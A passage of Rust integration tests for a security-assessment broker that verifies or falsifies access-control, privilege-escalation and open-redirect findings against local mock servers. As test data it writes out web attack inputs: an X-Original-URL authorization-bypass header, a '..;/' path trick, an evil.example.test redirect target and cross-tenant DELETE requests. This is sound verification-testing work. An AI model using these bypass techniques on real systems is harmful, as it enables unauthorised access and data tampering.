    // Case 1b: Transient 1st-attempt sentinel failure recovers on 1-retry -> Verified!
    insert_finding(
        "f-sentinel-retry",
        FindingClass::BrokenAccessControl,
        VerificationSpec::HttpReplay {
            method: "GET".into(),
            url: format!("{origin}/v1/flaky-sentinel/{victim_uuid}"),
            headers: auth_hdrs.clone(),
            body: None,
            expect_status: Some(200),
            expect_body_contains: Some("victim-flaky@acme.test".into()),
            expect_header_contains: None,
            negative_control_url: None,
            negative_control_method: None,
            negative_control_headers: BTreeMap::new(),
            negative_control_body: None,
            negative_control_must_not_contain: None,
            negative_control_must_not_contain_header: None,
            object_id_location: None,
            sentinel_object_id: None,
        },
    );
    let r_retry = broker
        .run_verification("verifier-1", None, "f-sentinel-retry")
        .await
        .unwrap();
    assert_eq!(r_retry.outcome, VerificationOutcome::Verified);

    // Case 2: Error-status differential (pos=400 validation error vs neg=403 -> Verified; pos=500 -> Falsified; pos=404 -> Falsified)
    let mut bypass_hdrs = auth_hdrs.clone();
    bypass_hdrs.insert("X-Original-URL".into(), "/v1/admin/roles".into());
    insert_finding(
        "f-err-diff-ok",
        FindingClass::PrivilegeEscalation,
        VerificationSpec::HttpReplay {
            method: "POST".into(),
            url: format!("{origin}/v1/admin/roles"),
            headers: bypass_hdrs.clone(),
            body: Some("{}".into()),
            expect_status: Some(400),
            expect_body_contains: Some(r#""field":"name""#.into()),
            expect_header_contains: None,
            negative_control_url: Some(format!("{origin}/v1/admin/roles")),
            negative_control_method: Some("POST".into()),
            negative_control_headers: auth_hdrs.clone(),
            negative_control_body: Some("{}".into()),
            negative_control_must_not_contain: None,
            negative_control_must_not_contain_header: None,
            object_id_location: None,
            sentinel_object_id: None,
        },
    );
    let r_diff_ok = broker
        .run_verification("verifier-1", None, "f-err-diff-ok")
        .await
        .unwrap();
    assert_eq!(
        r_diff_ok.outcome,
        VerificationOutcome::Verified,
        "400 handler validation vs 403 middleware block must Verify: {}",
        r_diff_ok.summary
    );

    insert_finding(
        "f-err-diff-500",
        FindingClass::PrivilegeEscalation,
        VerificationSpec::HttpReplay {
            method: "POST".into(),
            url: format!("{origin}/v1/admin/crash"),
            headers: bypass_hdrs.clone(),
            body: Some("{}".into()),
            expect_status: Some(500),
            expect_body_contains: Some("db panic".into()),
            expect_header_contains: None,
            negative_control_url: Some(format!("{origin}/v1/admin/crash")),
            negative_control_method: Some("POST".into()),
            negative_control_headers: auth_hdrs.clone(),
            negative_control_body: Some("{}".into()),
            negative_control_must_not_contain: None,
            negative_control_must_not_contain_header: None,
            object_id_location: None,
            sentinel_object_id: None,
        },
    );
    assert_eq!(
        broker
            .run_verification("verifier-1", None, "f-err-diff-500")
            .await
            .unwrap()
            .outcome,
        VerificationOutcome::Falsified,
        "500 response must remain Falsified even with negative control"
    );

    insert_finding(
        "f-err-diff-404",
        FindingClass::PrivilegeEscalation,
        VerificationSpec::HttpReplay {
            method: "POST".into(),
            url: format!("{origin}/v1/admin/roles/..;/miss"),
            headers: bypass_hdrs,
            body: Some("{}".into()),
            expect_status: Some(404),
            expect_body_contains: Some("Not Found".into()),
            expect_header_contains: None,
            negative_control_url: Some(format!("{origin}/v1/admin/roles")),
            negative_control_method: Some("POST".into()),
            negative_control_headers: auth_hdrs.clone(),
            negative_control_body: Some("{}".into()),
            negative_control_must_not_contain: None,
            negative_control_must_not_contain_header: None,
            object_id_location: None,
            sentinel_object_id: None,
        },
    );
    assert_eq!(
        broker
            .run_verification("verifier-1", None, "f-err-diff-404")
            .await
            .unwrap()
            .outcome,
        VerificationOutcome::Falsified,
        "404 router miss must NOT pass as error-differential auth bypass"
    );

    // Case 3a: Dynamic >40B requestId cannot bypass Gate B when needle is declared!
    insert_finding(
        "f-dyn-len-fp",
        FindingClass::BrokenAccessControl,
        VerificationSpec::HttpReplay {
            method: "GET".into(),
            url: format!("{origin}/v1/dyn-len-ignored/{victim_uuid}"),
            headers: auth_hdrs.clone(),
            body: None,
            expect_status: Some(200),
            expect_body_contains: Some("shared-tenant@acme.test".into()),
            expect_header_contains: None,
            negative_control_url: None,
            negative_control_method: None,
            negative_control_headers: BTreeMap::new(),
            negative_control_body: None,
            negative_control_must_not_contain: None,
            negative_control_must_not_contain_header: None,
            object_id_location: None,
            sentinel_object_id: None,
        },
    );
    assert_eq!(
        broker
            .run_verification("verifier-1", None, "f-dyn-len-fp")
            .await
            .unwrap()
            .outcome,
        VerificationOutcome::Falsified,
        ">16B dynamic requestId must not bypass needle-based Gate B"
    );

    // Case 3b: Query param `?orgId=<uuid>` with declared `object_id_location` -> Falsified when ignored!
    insert_finding(
        "f-query-ignored",
        FindingClass::BrokenAccessControl,
        VerificationSpec::HttpReplay {
            method: "GET".into(),
            url: format!("{origin}/v1/query-ignored?orgId={victim_uuid}"),
            headers: auth_hdrs.clone(),
            body: None,
            expect_status: Some(200),
            expect_body_contains: Some("shared-query@acme.test".into()),
            expect_header_contains: None,
            negative_control_url: None,
            negative_control_method: None,
            negative_control_headers: BTreeMap::new(),
            negative_control_body: None,
            negative_control_must_not_contain: None,
            negative_control_must_not_contain_header: None,
            object_id_location: Some("query:orgId".into()),
            sentinel_object_id: Some("11111111-2222-4333-8444-555555555555".into()),
        },
    );
    let r_q = broker
        .run_verification("verifier-1", None, "f-query-ignored")
        .await
        .unwrap();
    assert_eq!(r_q.outcome, VerificationOutcome::Falsified);
    assert!(r_q.summary.contains("ignored query object identifier"));

    // Case 3c: Unauthenticated GET (no credential headers) ignoring path ID -> Falsified!
    insert_finding(
        "f-no-cred-ignored",
        FindingClass::BrokenAccessControl,
        VerificationSpec::HttpReplay {
            method: "GET".into(),
            url: format!("{origin}/v1/public-ignored/{victim_uuid}"),
            headers: BTreeMap::new(),
            body: None,
            expect_status: Some(200),
            expect_body_contains: Some("public-default-banner-value".into()),
            expect_header_contains: None,
            negative_control_url: None,
            negative_control_method: None,
            negative_control_headers: BTreeMap::new(),
            negative_control_body: None,
            negative_control_must_not_contain: None,
            negative_control_must_not_contain_header: None,
            object_id_location: None,
            sentinel_object_id: None,
        },
    );
    assert_eq!(
        broker
            .run_verification("verifier-1", None, "f-no-cred-ignored")
            .await
            .unwrap()
            .outcome,
        VerificationOutcome::Falsified,
        "unauthenticated GET endpoint ignoring path ID must trigger Gate B"
    );

    // Case 3d: 24-hex ObjectId real IDOR where sentinel returns `200 {"id":null,"email":""}` -> stays Verified!
    insert_finding(
        "f-24hex-real-idor",
        FindingClass::BrokenAccessControl,
        VerificationSpec::HttpReplay {
            method: "GET".into(),
            url: format!("{origin}/v1/docs/{victim_oid}"),
            headers: auth_hdrs,
            body: None,
            expect_status: Some(200),
            expect_body_contains: Some("ceo-24hex@acme.test".into()),
            expect_header_contains: None,
            negative_control_url: None,
            negative_control_method: None,
            negative_control_headers: BTreeMap::new(),
            negative_control_body: None,
            negative_control_must_not_contain: None,
            negative_control_must_not_contain_header: None,
            object_id_location: Some("path:2".into()),
            sentinel_object_id: Some("65f1a2b3c4d5e6f70819dead".into()),
        },
    );
    assert_eq!(
        broker
            .run_verification("verifier-1", None, "f-24hex-real-idor")
            .await
            .unwrap()
            .outcome,
        VerificationOutcome::Verified,
        "real 24-hex IDOR where sentinel returns 200 empty record must remain Verified"
    );

    srv.abort();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn issue_88_tier1_http_sequence_header_assertions_and_scoped_browser_proxy() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    async fn read_full_http_req(s: &mut tokio::net::TcpStream) -> String {
        let mut buf = Vec::with_capacity(4096);
        let mut tmp = [0u8; 4096];
        let hdr_end = loop {
            let Ok(n) = s.read(&mut tmp).await else {
                return String::from_utf8_lossy(&buf).into_owned();
            };
            if n == 0 {
                return String::from_utf8_lossy(&buf).into_owned();
            }
            buf.extend_from_slice(&tmp[..n]);
            if let Some(pos) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
                break pos + 4;
            }
            if buf.len() > 32768 {
                break buf.len();
            }
        };
        let head = String::from_utf8_lossy(&buf[..hdr_end]);
        let content_len: usize = head
            .lines()
            .find_map(|l| {
                let (k, v) = l.split_once(':')?;
                if k.trim().eq_ignore_ascii_case("content-length") {
                    v.trim().parse().ok()
                } else {
                    None
                }
            })
            .unwrap_or(0);
        while buf.len() < hdr_end + content_len {
            let Ok(n) = s.read(&mut tmp).await else {
                break;
            };
            if n == 0 {
                break;
            }
            buf.extend_from_slice(&tmp[..n]);
        }
        String::from_utf8_lossy(&buf).into_owned()
    }

    let temp = tempfile::tempdir().unwrap();
    let proj_alive = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let proj_alive_srv = Arc::clone(&proj_alive);

    // Primary target server (`srv_app`) on 127.0.0.1:0
    let listener_app = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr_app = listener_app.local_addr().unwrap();
    let origin_app = format!("http://127.0.0.1:{}", addr_app.port());

    // Companion / cross-origin in-scope server (`srv_other`) on 127.0.0.1:0
    let listener_other = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr_other = listener_other.local_addr().unwrap();
    let origin_other = format!("http://127.0.0.1:{}", addr_other.port());

    let srv_app = tokio::spawn(async move {
        while let Ok((mut s, _)) = listener_app.accept().await {
            let alive = Arc::clone(&proj_alive_srv);
            tokio::spawn(async move {
                let req = read_full_http_req(&mut s).await;
                let first_line = req.lines().next().unwrap_or("");
                let mut parts = first_line.split_whitespace();
                let method = parts.next().unwrap_or("");
                let raw_target = parts.next().unwrap_or("");
                let path_and_q = if let Ok(u) = reqwest::Url::parse(raw_target) {
                    match u.query() {
                        Some(q) => format!("{}?{q}", u.path()),
                        None => u.path().to_string(),
                    }
                } else {
                    raw_target.to_string()
                };
                let req_lc = req.to_ascii_lowercase();
                let is_user_a = req_lc.contains("authorization: bearer tok_user_a");
                let is_user_b = req_lc.contains("authorization: bearer tok_user_b");

                let resp = match (method, path_and_q.as_str()) {
                    // 1. Stateful cross-tenant DELETE 204 sequence
                    ("POST", "/v1/projects") if is_user_a => {
                        alive.store(true, std::sync::atomic::Ordering::SeqCst);
                        let body = r#"{"id":"proj-8801","owner":"user_a","status":"active"}"#;
                        format!(
                            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                            body.len()
                        )
                    }
                    ("DELETE", "/v1/projects/proj-8801") => {
                        if is_user_b || is_user_a {
                            // BOLA bug: user_b can delete user_a's project with empty-body 204!
                            alive.store(false, std::sync::atomic::Ordering::SeqCst);
                            "HTTP/1.1 204 No Content\r\nContent-Length: 0\r\nConnection: close\r\n\r\n".to_string()
                        } else {
                            let body = r#"{"error":"unauthorized"}"#;
                            format!(
                                "HTTP/1.1 403 Forbidden\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                                body.len()
                            )
                        }
                    }
                    ("GET", "/v1/projects/proj-8801") if is_user_a => {
                        if alive.load(std::sync::atomic::Ordering::SeqCst) {
                            let body = r#"{"id":"proj-8801","owner":"user_a","status":"active"}"#;
                            format!(
                                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                                body.len()
                            )
                        } else {
                            let body = r#"{"error":"project_deleted"}"#;
                            format!(
                                "HTTP/1.1 404 Not Found\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                                body.len()
                            )
                        }
                    }
                    // 2. Fake write IDOR: ignores `:orgId` path param, mutates caller's own org, returns 200 {"ok":true}
                    ("POST", "/v1/orgs/org-victim/settings") if is_user_b => {
                        let body = r#"{"ok":true,"mutatedOrg":"org-b-self"}"#;
                        format!(
                            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                            body.len()
                        )
                    }
                    ("GET", "/v1/orgs/org-victim/settings") if is_user_a => {
                        let body = r#"{"orgId":"org-victim","plan":"enterprise-locked"}"#;
                        format!(
                            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                            body.len()
                        )
                    }
                    // 3. Open redirect 302 Location header assertion
                    ("GET", "/v1/redirect?next=https://evil.example.test") => {
                        "HTTP/1.1 302 Found\r\nLocation: https://evil.example.test/landing\r\nContent-Length: 0\r\nConnection: close\r\n\r\n".to_string()
                    }
                    ("GET", "/v1/redirect?next=/dashboard") => {
                        "HTTP/1.1 302 Found\r\nLocation: /dashboard\r\nContent-Length: 0\r\nConnection: close\r\n\r\n".to_string()
                    }
                    // 4. Empty-body 204 HttpReplay with 403 negative control vs 204 no-op
                    ("DELETE", "/v1/tokens/tok-victim") => {
                        if is_user_b {
                            "HTTP/1.1 204 No Content\r\nContent-Length: 0\r\nConnection: close\r\n\r\n".to_string()
                        } else {
                            let body = r#"{"error":"forbidden"}"#;
                            format!(
                                "HTTP/1.1 403 Forbidden\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                                body.len()
                            )
                        }
                    }
                    ("DELETE", "/v1/noop-204") => {
                        "HTTP/1.1 204 No Content\r\nContent-Length: 0\r\nConnection: close\r\n\r\n".to_string()
                    }
                    // 5. Header echo endpoint for BrowserCheck origin-scoped proxy verification
                    ("GET", "/echo-headers") => {
                        let body = serde_json::json!({ "raw_request": req }).to_string();
                        format!(
                            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                            body.len()
                        )
                    }
                    _ => "HTTP/1.1 404 Not Found\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}".to_string(),
                };
                let _ = s.write_all(resp.as_bytes()).await;
            });
        }
    });

    let srv_other = tokio::spawn(async move {
        while let Ok((mut s, _)) = listener_other.accept().await {
            tokio::spawn(async move {
                let req = read_full_http_req(&mut s).await;
                let body = serde_json::json!({ "raw_request": req }).to_string();
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = s.write_all(resp.as_bytes()).await;
            });
        }
    });

    let mut pol = BoundaryPolicy::authorized_assessment_default();
    pol.risk_rules.insert(
        RiskActionClass::ExploitDelivery,
        holmes_kernel::RiskTier::Auto,
    );
    let broker = setup_broker(
        &temp.path().join("case-88-runtime"),
        vec![
            TargetSpec::WebOrigin {
                origin: origin_app.clone(),
                notes: None,
            },
            TargetSpec::WebOrigin {
                origin: origin_other.clone(),
                notes: None,
            },
        ],
        pol,
    );

    // Seed auth_profiles.json with user_a & user_b
    let ws_dir = broker.store().workspace_dir();
    std::fs::create_dir_all(&ws_dir).unwrap();
    std::fs::write(
        ws_dir.join("auth_profiles.json"),
        serde_json::to_vec_pretty(&serde_json::json!({
            "user_a": { "headers": { "Authorization": "Bearer tok_user_a" } },
            "user_b": { "headers": { "Authorization": "Bearer tok_user_b" } }
        }))
        .unwrap(),
    )
    .unwrap();

    let seed_art = broker
        .http_request(
            ActorRole::Worker,
            "w1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin_app}/echo-headers"),
                ..Default::default()
            },
        )
        .await
        .unwrap()
        .artifact_hash;

    let propose = |id: &str, class: FindingClass, spec: VerificationSpec| {
        broker
            .store()
            .propose_finding(
                ActorRole::Worker,
                "w1",
                Finding {
                    id: id.into(),
                    title: format!("Test {id}"),
                    class,
                    severity_candidate: SeverityCandidate::High,
                    cwe: None,
                    target: origin_app.clone(),
                    summary: "Summary".into(),
                    impact: "Impact".into(),
                    remediation: None,
                    hypothesis_id: None,
                    primitive_ids: BTreeSet::new(),
                    artifact_hashes: [seed_art.clone()].into(),
                    verification: spec,
                    status: FindingStatus::Candidate,
                    proposed_by: "w1".into(),
                    proposed_at_revision: 0,
                    verifications: Vec::new(),
                    signoff: None,
                    granularity: holmes_kernel::FindingGranularity::EndpointLogic,
                    root_cause_key: None,
                    appends_to: None,
                    base_severity_candidate: None,
                    instances: Vec::new(),
                },
            )
            .unwrap();
    };

    // Case 1: 3-step stateful cross-tenant DELETE 204 (`user_a` create -> `user_b` DELETE 204 -> `user_a` GET 404) => Verified!
    propose(
        "f-88-seq-delete-204",
        FindingClass::BrokenAccessControl,
        VerificationSpec::HttpSequence {
            steps: vec![
                holmes_kernel::HttpSequenceStep {
                    method: "POST".into(),
                    url: format!("{origin_app}/v1/projects"),
                    auth_profile: Some("user_a".into()),
                    headers: BTreeMap::new(),
                    body: Some(r#"{"name":"secret-proj"}"#.into()),
                    expect_status: Some(200),
                    expect_body_contains: Some("proj-8801".into()),
                    expect_body_not_contains: None,
                    expect_header_contains: None,
                    extract_json_pointers: BTreeMap::from([("proj_id".into(), "/id".into())]),
                },
                holmes_kernel::HttpSequenceStep {
                    method: "DELETE".into(),
                    url: format!("{origin_app}/v1/projects/{{{{proj_id}}}}"),
                    auth_profile: Some("user_b".into()),
                    headers: BTreeMap::new(),
                    body: None,
                    expect_status: Some(204),
                    expect_body_contains: None,
                    expect_body_not_contains: None,
                    expect_header_contains: None,
                    extract_json_pointers: BTreeMap::new(),
                },
                holmes_kernel::HttpSequenceStep {
                    method: "GET".into(),
                    url: format!("{origin_app}/v1/projects/{{{{step0.proj_id}}}}"),
                    auth_profile: Some("user_a".into()),
                    headers: BTreeMap::new(),
                    body: None,
                    expect_status: Some(404),
                    expect_body_contains: Some("project_deleted".into()),
                    expect_body_not_contains: None,
                    expect_header_contains: None,
                    extract_json_pointers: BTreeMap::new(),
                },
            ],
        },
    );
    let r_seq_ok = broker
        .run_verification("verifier-1", None, "f-88-seq-delete-204")
        .await
        .unwrap();
    assert_eq!(
        r_seq_ok.outcome,
        VerificationOutcome::Verified,
        "3-step cross-tenant DELETE 204 sequence must Verify! Summary: {}",
        r_seq_ok.summary
    );
    assert!(
        r_seq_ok.artifact_hashes.len() >= 3,
        "All 3 sequence steps must record artifacts"
    );

    // Case 2: Fake write IDOR (`POST /v1/orgs/org-victim/settings` returns 200 ok, but victim org unchanged!) => Falsified!
    propose(
        "f-88-seq-fake-write-idor",
        FindingClass::BrokenAccessControl,
        VerificationSpec::HttpSequence {
            steps: vec![
                holmes_kernel::HttpSequenceStep {
                    method: "GET".into(),
                    url: format!("{origin_app}/v1/orgs/org-victim/settings"),
                    auth_profile: Some("user_a".into()),
                    headers: BTreeMap::new(),
                    body: None,
                    expect_status: Some(200),
                    expect_body_contains: Some("enterprise-locked".into()),
                    expect_body_not_contains: None,
                    expect_header_contains: None,
                    extract_json_pointers: BTreeMap::new(),
                },
                holmes_kernel::HttpSequenceStep {
                    method: "POST".into(),
                    url: format!("{origin_app}/v1/orgs/org-victim/settings"),
                    auth_profile: Some("user_b".into()),
                    headers: BTreeMap::new(),
                    body: Some(r#"{"plan":"downgraded"}"#.into()),
                    expect_status: Some(200),
                    expect_body_contains: None,
                    expect_body_not_contains: None,
                    expect_header_contains: None,
                    extract_json_pointers: BTreeMap::new(),
                },
                holmes_kernel::HttpSequenceStep {
                    method: "GET".into(),
                    url: format!("{origin_app}/v1/orgs/org-victim/settings"),
                    auth_profile: Some("user_a".into()),
                    headers: BTreeMap::new(),
                    body: None,
                    expect_status: Some(200),
                    expect_body_contains: Some("downgraded".into()),
                    expect_body_not_contains: Some("enterprise-locked".into()),
                    expect_header_contains: None,
                    extract_json_pointers: BTreeMap::new(),
                },
            ],
        },
    );
    let r_fake_write = broker
        .run_verification("verifier-1", None, "f-88-seq-fake-write-idor")
        .await
        .unwrap();
    assert_eq!(
        r_fake_write.outcome,
        VerificationOutcome::Falsified,
        "Fake write IDOR leaving victim unchanged must be Falsified! Summary: {}",
        r_fake_write.summary
    );

    // Case 3a & 3b: HttpReplay `expect_header_contains` (302 Open Redirect hit => Verified, miss => Falsified)
    propose(
        "f-88-redir-hit",
        FindingClass::WebApi,
        VerificationSpec::HttpReplay {
            method: "GET".into(),
            url: format!("{origin_app}/v1/redirect?next=https://evil.example.test"),
            headers: BTreeMap::new(),
            body: None,
            expect_status: Some(302),
            expect_body_contains: None,
            expect_header_contains: Some("location: https://evil.example.test".into()),
            negative_control_url: Some(format!("{origin_app}/v1/redirect?next=/dashboard")),
            negative_control_method: Some("GET".into()),
            negative_control_headers: BTreeMap::new(),
            negative_control_body: None,
            negative_control_must_not_contain: None,
            negative_control_must_not_contain_header: Some("evil.example.test".into()),
            object_id_location: None,
            sentinel_object_id: None,
        },
    );
    assert_eq!(
        broker
            .run_verification("verifier-1", None, "f-88-redir-hit")
            .await
            .unwrap()
            .outcome,
        VerificationOutcome::Verified
    );

    propose(
        "f-88-redir-miss",
        FindingClass::WebApi,
        VerificationSpec::HttpReplay {
            method: "GET".into(),
            url: format!("{origin_app}/v1/redirect?next=/dashboard"),
            headers: BTreeMap::new(),
            body: None,
            expect_status: Some(302),
            expect_body_contains: None,
            expect_header_contains: Some("location: https://evil.example.test".into()),
            negative_control_url: None,
            negative_control_method: None,
            negative_control_headers: BTreeMap::new(),
            negative_control_body: None,
            negative_control_must_not_contain: None,
            negative_control_must_not_contain_header: None,
            object_id_location: None,
            sentinel_object_id: None,
        },
    );
    assert_eq!(
        broker
            .run_verification("verifier-1", None, "f-88-redir-miss")
            .await
            .unwrap()
            .outcome,
        VerificationOutcome::Falsified
    );

    // Case 4a & 4b: HttpReplay empty-body 204 status differential (403 neg => Verified; 204 neg => Falsified)
    propose(
        "f-88-204-real",
        FindingClass::BrokenAccessControl,
        VerificationSpec::HttpReplay {
            method: "DELETE".into(),
            url: format!("{origin_app}/v1/tokens/tok-victim"),
            headers: BTreeMap::from([("Authorization".into(), "Bearer tok_user_b".into())]),
            body: None,
            expect_status: Some(204),
            expect_body_contains: None,
            expect_header_contains: None,
            negative_control_url: Some(format!("{origin_app}/v1/tokens/tok-victim")),
            negative_control_method: Some("DELETE".into()),
            negative_control_headers: BTreeMap::new(),
            negative_control_body: None,
            negative_control_must_not_contain: None,
            negative_control_must_not_contain_header: None,
            object_id_location: None,
            sentinel_object_id: None,
        },
    );
    assert_eq!(
        broker
            .run_verification("verifier-1", None, "f-88-204-real")
            .await
            .unwrap()
            .outcome,
        VerificationOutcome::Verified
    );

    propose(
        "f-88-204-noop",
        FindingClass::BrokenAccessControl,
        VerificationSpec::HttpReplay {
            method: "DELETE".into(),
            url: format!("{origin_app}/v1/noop-204"),
            headers: BTreeMap::from([("Authorization".into(), "Bearer tok_user_b".into())]),
            body: None,
            expect_status: Some(204),
            expect_body_contains: None,
            expect_header_contains: None,
            negative_control_url: Some(format!("{origin_app}/v1/noop-204")),
            negative_control_method: Some("DELETE".into()),
            negative_control_headers: BTreeMap::new(),
            negative_control_body: None,
            negative_control_must_not_contain: None,
            negative_control_must_not_contain_header: None,
            object_id_location: None,
            sentinel_object_id: None,
        },
    );
    assert_eq!(
        broker
            .run_verification("verifier-1", None, "f-88-204-noop")
            .await
            .unwrap()
            .outcome,
        VerificationOutcome::Falsified
    );

    // Case 5: Origin-scoped BrowserCheck header proxy + MV3 extension never leak credentials cross-origin!
    let egress = crate::proxy::EgressProxy::start(
        broker.store().clone(),
        broker.approvals().clone(),
        broker.events().clone(),
    )
    .await
    .unwrap();
    let target_parsed = reqwest::Url::parse(&format!("{origin_app}/echo-headers")).unwrap();
    let injected_hdrs = BTreeMap::from([
        ("Cookie".into(), "sid=browser_secret_only_app".into()),
        ("Authorization".into(), "Bearer tok_user_a".into()),
    ]);
    let (scoped_proxy_url, scoped_handle) = crate::broker::spawn_ephemeral_origin_header_proxy(
        &target_parsed,
        injected_hdrs.clone(),
        &egress.proxy_url(),
    )
    .await
    .unwrap();

    let px_client = reqwest::Client::builder()
        .proxy(reqwest::Proxy::all(&scoped_proxy_url).unwrap())
        .build()
        .unwrap();

    let echo_same: serde_json::Value = px_client
        .get(format!("{origin_app}/echo-headers"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let raw_same = echo_same["raw_request"].as_str().unwrap_or("");
    assert!(
        raw_same.contains("browser_secret_only_app") && raw_same.contains("Bearer tok_user_a"),
        "Same-origin request must receive injected BrowserCheck headers! Got: {raw_same}"
    );

    let echo_cross: serde_json::Value = px_client
        .get(format!("{origin_other}/echo-headers"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let raw_cross = echo_cross["raw_request"].as_str().unwrap_or("");
    assert!(
        !raw_cross.contains("browser_secret_only_app") && !raw_cross.contains("tok_user_a"),
        "Cross-origin request MUST NEVER receive target-scoped BrowserCheck credentials! Got: {raw_cross}"
    );

    // Verify MV3 declarativeNetRequest manifest/rules strictly pin to exact HTTPS origin + port.
    let https_target = reqwest::Url::parse("https://app.acme.test:8443/admin").unwrap();
    let ext_dir = crate::broker::write_ephemeral_mv3_header_extension(
        temp.path(),
        &https_target,
        &injected_hdrs,
    )
    .unwrap();
    let manifest_txt = std::fs::read_to_string(ext_dir.join("manifest.json")).unwrap();
    let rules_txt = std::fs::read_to_string(ext_dir.join("rules.json")).unwrap();
    assert!(manifest_txt.contains("https://app.acme.test:8443/*"));
    assert!(rules_txt.contains("https://app.acme.test:8443/"));

    scoped_handle.abort();
    drop(egress);
    srv_app.abort();
    srv_other.abort();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn issue_89_error_diff_gate_b_no_conflict_wire_query_bytes_oob_inconclusive_and_weak_needle()
{
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let seen_request_lines: Arc<std::sync::Mutex<Vec<String>>> =
        Arc::new(std::sync::Mutex::new(Vec::new()));
    let seen_srv = Arc::clone(&seen_request_lines);

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let origin = format!("http://127.0.0.1:{}", addr.port());
    let victim_uuid = "37ca6f98-90b9-47d9-86c4-4a49c3da1c32";

    let srv = tokio::spawn(async move {
        while let Ok((mut s, _)) = listener.accept().await {
            let seen_c = Arc::clone(&seen_srv);
            tokio::spawn(async move {
                let mut buf = [0u8; 4096];
                let n = s.read(&mut buf).await.unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]).to_string();
                let first_line = req.lines().next().unwrap_or("").to_string();
                seen_c.lock().unwrap().push(first_line.clone());

                let mut parts = first_line.split_whitespace();
                let _method = parts.next().unwrap_or("");
                let raw_target = parts.next().unwrap_or("");
                let req_lc = req.to_ascii_lowercase();
                let has_auth = req_lc.contains("authorization: bearer low_priv_tok");

                let (status_line, body): (&str, String) = if raw_target.starts_with("/v1/orgs/")
                    && raw_target.ends_with("/audit-export")
                {
                    // #89.2: Handler checks auth (401 when unauth), then validates query/body params BEFORE
                    // querying `:orgId`, returning `400 {"errors":[{"field":"name"}]}` for BOTH real and sentinel UUIDs!
                    if !has_auth {
                        ("401 Unauthorized", r#"{"error":"unauthorized"}"#.into())
                    } else {
                        (
                            "400 Bad Request",
                            r#"{"errors":[{"field":"name","reason":"required"}]}"#.into(),
                        )
                    }
                } else if raw_target.starts_with("/v1/signed-lookup?") {
                    // #89.4: Strict query signature check — requires exact literal `sig=a%20b%2Fc~d&e=` on the wire!
                    if !raw_target.contains("&sig=a%20b%2Fc~d&e=") {
                        (
                            "403 Forbidden",
                            r#"{"error":"signature_encoding_corrupted"}"#.into(),
                        )
                    } else if raw_target.contains(victim_uuid) {
                        (
                                "200 OK",
                                r#"{"id":"37ca6f98-90b9-47d9-86c4-4a49c3da1c32","email":"ceo-signed@acme.test"}"#
                                    .into(),
                            )
                    } else {
                        ("404 Not Found", r#"{"error":"not_found"}"#.into())
                    }
                } else if raw_target.starts_with("/v1/skeleton-users/") {
                    // #89.5b: Real IDOR that returns `200 {"id":null,"email":""}` skeleton for unknown IDs!
                    if !has_auth {
                        ("401 Unauthorized", r#"{"error":"unauthorized"}"#.into())
                    } else if raw_target.ends_with(victim_uuid) {
                        (
                            "200 OK",
                            r#"{"id":"u-victim","email":"ceo-skeleton@acme.test"}"#.into(),
                        )
                    } else {
                        ("200 OK", r#"{"id":null,"email":""}"#.into())
                    }
                } else {
                    ("404 Not Found", r#"{"error":"not_found"}"#.into())
                };

                let resp = format!(
                    "HTTP/1.1 {status_line}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = s.write_all(resp.as_bytes()).await;
            });
        }
    });

    let temp = tempfile::tempdir().unwrap();
    let mut pol = BoundaryPolicy::authorized_assessment_default();
    pol.risk_rules.insert(
        RiskActionClass::ExploitDelivery,
        holmes_kernel::RiskTier::Auto,
    );
    let broker = setup_broker(
        &temp.path().join("case-89-runtime"),
        vec![TargetSpec::WebOrigin {
            origin: origin.clone(),
            notes: None,
        }],
        pol,
    );
    let seed_art = broker
        .store()
        .store_artifact(ActorRole::Worker, "w1", "text/plain", "seed", b"ok")
        .unwrap()
        .hash;
    let auth_hdrs = BTreeMap::from([("Authorization".into(), "Bearer low_priv_tok".into())]);

    let propose = |id: &str, class: FindingClass, spec: VerificationSpec| {
        broker
            .store()
            .propose_finding(
                ActorRole::Worker,
                "w1",
                Finding {
                    id: id.into(),
                    title: format!("Test {id}"),
                    class,
                    severity_candidate: SeverityCandidate::High,
                    cwe: None,
                    target: origin.clone(),
                    summary: "s".into(),
                    impact: "i".into(),
                    remediation: None,
                    hypothesis_id: None,
                    primitive_ids: BTreeSet::new(),
                    artifact_hashes: [seed_art.clone()].into(),
                    verification: spec,
                    status: FindingStatus::Candidate,
                    proposed_by: "w1".into(),
                    proposed_at_revision: 0,
                    verifications: Vec::new(),
                    signoff: None,
                    granularity: holmes_kernel::FindingGranularity::EndpointLogic,
                    root_cause_key: None,
                    appends_to: None,
                    base_severity_candidate: None,
                    instances: Vec::new(),
